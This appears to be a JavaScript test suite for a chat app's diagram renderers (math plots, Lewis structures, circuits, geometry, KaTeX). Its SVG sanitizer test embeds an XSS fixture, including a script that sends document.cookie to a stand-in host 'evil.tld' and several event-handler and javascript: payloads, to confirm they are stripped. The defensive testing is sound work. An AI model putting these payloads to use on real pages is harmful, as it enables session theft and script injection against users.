import assert from "node:assert/strict";
import fs from "node:fs";
import { createRequire } from "node:module";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import katex from "katex";
import "katex/contrib/mhchem";
import ts from "typescript";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const frontendRoot = path.resolve(__dirname, "..");
const nodeRequire = createRequire(import.meta.url);

function loadTsModule(relPath) {
  const fullPath = path.join(frontendRoot, relPath);
  const src = fs.readFileSync(fullPath, "utf8");
  const { outputText } = ts.transpileModule(sourceWithRelativeClean(src), {
    compilerOptions: {
      module: ts.ModuleKind.CommonJS,
      target: ts.ScriptTarget.ES2022,
      esModuleInterop: true,
    },
  });
  const mod = { exports: {} };
  const fn = new Function("exports", "require", "module", outputText);
  fn(
    mod.exports,
    (id) => {
      if (id.startsWith("./") || id.startsWith("../")) {
        const base = path.join(path.dirname(relPath), id);
        const candidate = fs.existsSync(path.join(frontendRoot, `${base}.ts`)) ? `${base}.ts` : `${base}.tsx`;
        return loadTsModule(candidate);
      }
      return nodeRequire(id);
    },
    mod,
  );
  return mod.exports;
}

function sourceWithRelativeClean(src) {
  return src;
}

const registry = loadTsModule("lib/diagrams/diagram-registry.ts");
const mathEngine = loadTsModule("lib/diagrams/math-plot-engine.ts");
const lewisEngine = loadTsModule("lib/diagrams/lewis-engine.ts");
const circuitEngine = loadTsModule("lib/diagrams/circuit-engine.ts");
const geometryEngine = loadTsModule("lib/diagrams/geometry-engine.ts");
const svgSanitizer = loadTsModule("lib/diagrams/svg-diagram-sanitizer.ts");

test("diagramKindFromLang et diagramKindFromClass reconnaissent tous les blocs scientifiques", () => {
  assert.equal(registry.diagramKindFromLang("clair-lewis"), "lewis");
  assert.equal(registry.diagramKindFromLang("clair-molecule"), "molecule");
  assert.equal(registry.diagramKindFromLang("smiles"), "molecule");
  assert.equal(registry.diagramKindFromLang("clair-plot"), "plot");
  assert.equal(registry.diagramKindFromLang("clair-circuit"), "circuit");
  assert.equal(registry.diagramKindFromLang("circuit"), "circuit");
  assert.equal(registry.diagramKindFromLang("clair-geometry"), "geometry");
  assert.equal(registry.diagramKindFromLang("clair-geo"), "geometry");
  assert.equal(registry.diagramKindFromLang("mermaid"), "mermaid");
  assert.equal(registry.diagramKindFromLang("clair-svg"), "svg");
  assert.equal(registry.diagramKindFromLang("python"), null);

  assert.equal(registry.diagramKindFromClass("language-clair-lewis"), "lewis");
  assert.equal(registry.diagramKindFromClass("language-clair-circuit"), "circuit");
  assert.equal(registry.diagramKindFromClass("language-clair-geometry"), "geometry");
  assert.equal(registry.diagramKindFromClass("foo language-clair-plot bar"), "plot");
  assert.equal(registry.diagramKindFromClass("language-typescript"), null);
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("clair-lewis"), true);
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("clair-circuit"), true);
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("clair-geometry"), true);
  assert.equal(registry.NON_CANVAS_DIAGRAM_LANGS.has("mermaid"), true);
});

test("math-plot-engine évalue l'AST sans eval, gère -x^2, pi, ln et coupe 1/x aux discontinuités", () => {
  const fnNegSq = mathEngine.compileMathExpression("-x^2");
  assert.equal(fnNegSq(2), -4);
  assert.equal(fnNegSq(-3), -9);

  const fnTrig = mathEngine.compileMathExpression("2sin(pi/2) + cos(0)");
  assert.ok(Math.abs(fnTrig(0) - 3) < 1e-9);

  const fnImplicit = mathEngine.compileMathExpression("2x(x+1)");
  assert.equal(fnImplicit(3), 24);

  const fnAbs = mathEngine.compileMathExpression("|x - 5| + ln(e)");
  assert.ok(Math.abs(fnAbs(2) - 4) < 1e-9);

  // Rejet d'expression malveillante ou trop longue
  assert.throws(() => mathEngine.compileMathExpression("process.exit(1)"));
  assert.throws(() => mathEngine.compileMathExpression("window.alert(1)"));
  assert.throws(() => mathEngine.compileMathExpression("x+".repeat(250) + "1"));

  // Discontinuité 1/x sur [-4, 4] : au moins 2 sous-segments séparés sans traverser l'asymptote
  const specInv = mathEngine.parsePlotSpec(
    JSON.stringify({
      title: "Fonction inverse",
      domain: [-4, 4],
      range: [-5, 5],
      functions: [{ expr: "1/x", label: "1/x" }],
      asymptotes: [{ x: 0, label: "x = 0" }],
      shadedAreas: [{ expr: "1/x", from: 1, to: 3, label: "Aire" }],
    }),
  );
  const geom = mathEngine.buildPlotGeometry(specInv, 640, 380);
  assert.equal(geom.curves.length, 1);
  assert.ok(geom.curves[0].paths.length >= 2, "1/x doit être découpée en au moins 2 branches");
  assert.equal(geom.asymptotes.length, 1);
  assert.equal(geom.shadedAreas.length, 1);

  const probe = geom.evaluateAtX(2);
  assert.ok(Math.abs(probe[0].y - 0.5) < 1e-9);
});

test("lewis-engine place VSEPR, doublets non liants, lacunes et charges sans collision", () => {
  const h2o = lewisEngine.parseLewisSpec(
    JSON.stringify({
      title: "Eau",
      atoms: [
        { id: "O1", el: "O", lonePairs: 2 },
        { id: "H1", el: "H" },
        { id: "H2", el: "H" },
      ],
      bonds: [
        { from: "O1", to: "H1", order: 1 },
        { from: "O1", to: "H2", order: 1 },
      ],
    }),
  );
  const layoutH2O = lewisEngine.computeLewisLayout(h2o);
  assert.equal(layoutH2O.atoms.length, 3);
  const oxy = layoutH2O.atoms.find((a) => a.id === "O1");
  assert.equal(oxy.lonePairs.length, 2);

  // BF3 avec lacune électronique + NH4+ avec charge et liaisons Cram
  const bf3 = lewisEngine.parseLewisSpec(
    JSON.stringify({
      atoms: [
        { id: "B1", el: "B", vacancy: true },
        { id: "F1", el: "F", lonePairs: 3 },
        { id: "F2", el: "F", lonePairs: 3 },
        { id: "F3", el: "F", lonePairs: 3 },
      ],
      bonds: [
        { from: "B1", to: "F1", order: 1 },
        { from: "B1", to: "F2", order: 1, stereo: "wedge" },
        { from: "B1", to: "F3", order: 1, stereo: "dash" },
      ],
    }),
  );
  const layoutBf3 = lewisEngine.computeLewisLayout(bf3);
  assert.equal(layoutBf3.atoms[0].vacancies.length, 1);
  assert.equal(layoutBf3.bonds[1].stereo, "wedge");
  assert.equal(layoutBf3.bonds[2].stereo, "dash");

  const nh4 = lewisEngine.parseLewisSpec(
    JSON.stringify({
      overallCharge: 1,
      atoms: [
        { id: "N1", el: "N", charge: 1 },
        { id: "H1", el: "H" },
        { id: "H2", el: "H" },
        { id: "H3", el: "H" },
        { id: "H4", el: "H" },
      ],
      bonds: [
        { from: "N1", to: "H1" },
        { from: "N1", to: "H2" },
        { from: "N1", to: "H3" },
        { from: "N1", to: "H4" },
      ],
    }),
  );
  const layoutNh4 = lewisEngine.computeLewisLayout(nh4);
  assert.ok(layoutNh4.bracketBox);
  assert.equal(layoutNh4.atoms[0].formalCharge.label, "+");
});

test("svg-diagram-sanitizer neutralise tout vecteur XSS et préserve les schémas vectoriels", () => {
  const dirty = `
    <svg viewBox="0 0 400 200" onload="alert(1)">
      <defs>
        <marker id="arrow" markerWidth="10" markerHeight="10" refX="8" refY="3" orient="auto">
          <path d="M0,0 L8,3 L0,6 Z" fill="currentColor" />
        </marker>
      </defs>
      <script>fetch("https://evil.tld/?c="+document.cookie)</script>
      <foreignObject width="100" height="100"><body xmlns="http://www.w3.org/1999/xhtml"><img src="x" onerror="alert(1)"/></body></foreignObject>
      <use href="https://evil.tld/payload.svg#x" />
      <rect x="10" y="10" width="80" height="40" style="fill:url(https://evil.tld/leak);stroke:black" onclick="alert(2)" />
      <line x1="90" y1="30" x2="220" y2="30" stroke="currentColor" marker-end="url(#arrow)" />
      <a href="javascript:alert(3)"><text x="120" y="25">Force F</text></a>
    </svg>
  `;
  const res = svgSanitizer.sanitizeSvgMarkup(dirty);
  assert.equal(res.ok, true);
  assert.doesNotMatch(res.svg, /<script/i);
  assert.doesNotMatch(res.svg, /foreignObject/i);
  assert.doesNotMatch(res.svg, /onload|onclick|onerror/i);
  assert.doesNotMatch(res.svg, /javascript:/i);
  assert.doesNotMatch(res.svg, /evil\.tld/i);
  assert.match(res.svg, /<marker\b/);
  assert.match(res.svg, /markerWidth="10"/);
  assert.match(res.svg, /marker-end="url\(#arrow\)"/);
  assert.match(res.svg, /<line\b/);
});

test("katex + mhchem rend les équations chimiques et ions sans erreur", () => {
  const html = katex.renderToString("\\ce{CH4 + 2O2 -> CO2 + 2H2O} \\quad \\ce{SO4^2-}", {
    throwOnError: true,
    strict: false,
  });
  assert.doesNotMatch(html, /katex-error/);
  assert.match(html, /CO/);
  assert.match(html, /SO/);
});

test("code-canvas exclut les blocs schémas scientifiques sans path explicite", () => {
  const canvasCode = fs.readFileSync(path.join(frontendRoot, "lib/code-canvas.ts"), "utf8");
  assert.match(canvasCode, /NON_CANVAS_DIAGRAM_LANGS\.has\(language\)/);
  assert.match(canvasCode, /from "\.\/diagrams\/diagram-registry"/);
});

test("invariants CSS/sécurité et câblage universel de ChatDiagramBlock sur toutes les surfaces", () => {
  const css = fs.readFileSync(path.join(frontendRoot, "components/diagrams/ChatDiagramBlock.module.css"), "utf8");
  assert.doesNotMatch(css, /#[0-9a-fA-F]{3,8}\b/);
  assert.doesNotMatch(css, /transition\s*:\s*all/i);
  assert.match(css, /prefers-reduced-motion:\s*reduce/);
  assert.match(css, /tabular-nums/);

  const diagFiles = [
    "lib/diagrams/diagram-registry.ts",
    "lib/diagrams/math-plot-engine.ts",
    "lib/diagrams/lewis-engine.ts",
    "lib/diagrams/circuit-engine.ts",
    "lib/diagrams/geometry-engine.ts",
    "lib/diagrams/svg-diagram-sanitizer.ts",
    "components/diagrams/ChatDiagramBlock.tsx",
    "components/diagrams/LewisDiagramView.tsx",
    "components/diagrams/MathPlotView.tsx",
    "components/diagrams/CircuitDiagramView.tsx",
    "components/diagrams/GeometryDiagramView.tsx",
    "components/diagrams/MoleculeSmilesView.tsx",
    "components/diagrams/MermaidDiagramView.tsx",
    "components/diagrams/InlineSvgDiagramView.tsx",
  ];
  for (const rel of diagFiles) {
    const src = fs.readFileSync(path.join(frontendRoot, rel), "utf8");
    assert.doesNotMatch(src, /:\s*any\b/, `Type any interdit dans ${rel}`);
    assert.doesNotMatch(src, /\beval\s*\(|new\s+Function\s*\(/, `eval/Function interdit dans ${rel}`);
  }

  const surfaces = [
    "components/chat-app.tsx",
    "components/chat-focus-discussion-modal.tsx",
    "components/jarvis-hud-drawer.tsx",
    "components/math-markdown.tsx",
    "components/flashback/RichMarkdownMath.tsx",
    "components/arena-round-view.tsx",
    "components/arena-verdict-section.tsx",
    "components/deep-search-modal.tsx",
    "components/brain-live-blocks.tsx",
  ];
  for (const rel of surfaces) {
    const src = fs.readFileSync(path.join(frontendRoot, rel), "utf8");
    assert.match(src, /ChatDiagramBlock/, `ChatDiagramBlock doit être câblé dans ${rel}`);
  }

  const dispatcher = fs.readFileSync(path.join(frontendRoot, "lib/chat-studio-dispatcher.ts"), "utf8");
  assert.match(dispatcher, /command:\s*"illustration"/);
});

test("circuit-engine soude les nœuds, détecte les jonctions >= 3 et sépare flèches u/i et label", () => {
  const spec = circuitEngine.parseCircuitSpec(
    JSON.stringify({
      title: "Pont diviseur + condensateur",
      standard: "iec",
      nodes: {
        A: [0, 2],
        B: [0, 0],
        C: [2, 0],
        D: [4, 0],
        E: [4, 2],
        F: [2, 2],
      },
      components: [
        { type: "voltage_source", from: "A", to: "B", label: "E", voltageArrow: "E" },
        { type: "resistor", from: "B", to: "C", label: "R₁", currentArrow: "i₁" },
        { type: "resistor", from: "C", to: "D", label: "R₂", voltageArrow: "u₂" },
        { type: "capacitor", from: "C", to: "F", label: "C" },
        { type: "wire", from: "D", to: "E" },
        { type: "wire", from: "E", to: "F" },
        { type: "wire", from: "F", to: "A" },
      ],
      ground: "F",
    }),
  );
  const layout = circuitEngine.computeCircuitLayout(spec);
  assert.equal(layout.dipoles.length, 7);
  assert.equal(layout.monopoles.length, 1);
  // Les nœuds C (3 branches) et F (3 fils + masse) doivent avoir des points de jonction
  assert.ok(layout.junctions.length >= 2, "Doit détecter les nœuds de degré >= 3");

  const r1 = layout.dipoles[1];
  assert.ok(r1.currentArrow);
  assert.ok(r1.labelPos);
  const r2 = layout.dipoles[2];
  assert.ok(r2.voltageArrow);
  assert.ok(r2.labelPos);
  // Label et flèche de tension doivent être de part et d'autre du dipôle
  const distLabelVoltage = Math.hypot(
    r2.labelPos.x - r2.voltageArrow.labelPos.x,
    r2.labelPos.y - r2.voltageArrow.labelPos.y,
  );
  assert.ok(distLabelVoltage > 30, "Le label et u₂ ne doivent pas se superposer");
});

test("geometry-engine garde un ratio 1:1 exact et résout projeté orthogonal, milieu et cercle circonscrit", () => {
  const spec = geometryEngine.parseGeometrySpec(
    JSON.stringify({
      title: "Hauteur et cercle circonscrit",
      points: [
        { id: "A", x: 0, y: 0 },
        { id: "B", x: 6, y: 0 },
        { id: "C", x: 2, y: 3.5 },
        { id: "H", construct: { op: "project", point: "C", on: ["A", "B"] } },
        { id: "M", construct: { op: "midpoint", of: ["A", "B"] } },
      ],
      polygons: [{ points: ["A", "B", "C"], fill: true }],
      segments: [
        { from: "C", to: "H", dashed: true, label: "h" },
        { from: "A", to: "M", ticks: 1 },
        { from: "M", to: "B", ticks: 1 },
      ],
      circles: [{ circumcircle: ["A", "B", "C"], dashed: true }],
      rightAngles: [{ points: ["C", "H", "B"] }],
      angles: [{ points: ["C", "A", "B"], label: "α" }],
    }),
  );
  const layout = geometryEngine.computeGeometryLayout(spec, 540);
  const pt = (id) => layout.points.find((p) => p.id === id);
  const A = pt("A");
  const B = pt("B");
  const C = pt("C");
  const H = pt("H");
  const M = pt("M");
  assert.ok(A && B && C && H && M);

  // Vérifie orthogonalité stricte CH . AB == 0 dans le repère pixel 1:1
  const dot = (C.x - H.x) * (B.x - A.x) + (C.y - H.y) * (B.y - A.y);
  assert.ok(Math.abs(dot) < 1e-6, `CH doit être orthogonal à AB (dot=${dot})`);

  // Vérifie que M est au milieu exact de AB
  assert.ok(Math.abs(M.x - (A.x + B.x) / 2) < 1e-6);
  assert.ok(Math.abs(M.y - (A.y + B.y) / 2) < 1e-6);

  // Vérifie que le cercle circonscrit passe exactement par A, B et C (ratio 1:1 prouvé)
  const circle = layout.circles[0];
  assert.ok(circle);
  for (const vertex of [A, B, C]) {
    const dist = Math.hypot(vertex.x - circle.cx, vertex.y - circle.cy);
    assert.ok(Math.abs(dist - circle.r) < 1e-4, `Sommet ${vertex.id} hors cercle: ${dist} vs ${circle.r}`);
  }
  assert.equal(layout.rightAngles.length, 1);
  assert.equal(layout.angles.length, 1);
  assert.equal(layout.segments[1].tickMarks.length, 1);
});
